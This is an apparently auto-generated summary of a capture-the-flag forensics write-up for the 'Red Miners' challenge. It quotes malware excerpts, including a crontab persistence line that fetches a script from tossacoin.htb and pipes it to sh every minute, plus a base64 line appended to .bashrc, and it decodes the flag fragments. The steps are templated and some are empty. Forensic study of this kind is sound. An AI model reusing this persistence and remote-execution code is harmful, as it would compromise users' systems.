# Red Miners

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44BC370FAC52AEA5`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Challenges/Forensics/Red Miners/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Forensics/Red%20Miners/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Red Miners.

## Concept

Reproduce the documented solution for Red Miners and recover the flag.

## Objective

Reproduce the documented solution for Red Miners and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

curl, wget

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
echo "ZXhwb3J0IHBhcnQ0PSJfdGgzX3IzZF9wbDRuM3R9Ig==" | base64 -d >> /home/$USER/.bashrc

------

check_if_operation_is_active() {
  local url="http://tossacoin.htb/cGFydDI9Il90aDMxcl93NHkiCg=="

  if curl --silent --head --request GET "$url" | grep "200 OK" >/dev/null; then
    echo "Internet is enabled."
  else
    exit 1
  fi
}

------

crontab -l | sed '/#wget/d' | crontab -
crontab -l | sed '/#curl/d' | crontab -
crontab -l | grep -e "tossacoin.htb" | grep -v grep
if [$? -eq 0]; then
  echo "cron good"
else
  (
    crontab -l 2>/dev/null
    echo '* * * * * $LDR http://tossacoin.htb/ex.sh | sh & echo -n cGFydDE9IkhUQnttMW4xbmciCg==|base64 -d > /dev/null 2>&1'
  ) | crontab -
fi

------

checkExists() {
  CHECK_PATH=$1
  MD5=$2
  sum=$(md5sum $CHECK_PATH | awk '{ print $1}')
  retval=""
  if ["$MD5" = "$sum"]; then
    echo >&2 "$CHECK_PATH is $MD5"
    retval="true"
  else
    echo >&2 "$CHECK_PATH is not $MD5, actual $sum"
    retval="false"
  fi

  dest=$(echo "X3QwX200cnN9Cg=="|base64 -d)
  if [[! -d $dest]];
  then
    mkdir -p "$BIN_PATH/$dest"
  fi
  cp $CHECK_PATH $BIN_PATH/$dest
  echo "$retval"
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
cGFydDE9IkhUQnttMW4xbmciCg== --> part1="<REDACTED_FLAG>
ZXhwb3J0IHBhcnQ0PSJfdGgzX3IzZF9wbDRuM3R9Ig== --> export part4="_th3_r3d_pl4n3t}"

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Challenges/Forensics/Red Miners/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Forensics/Red%20Miners/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
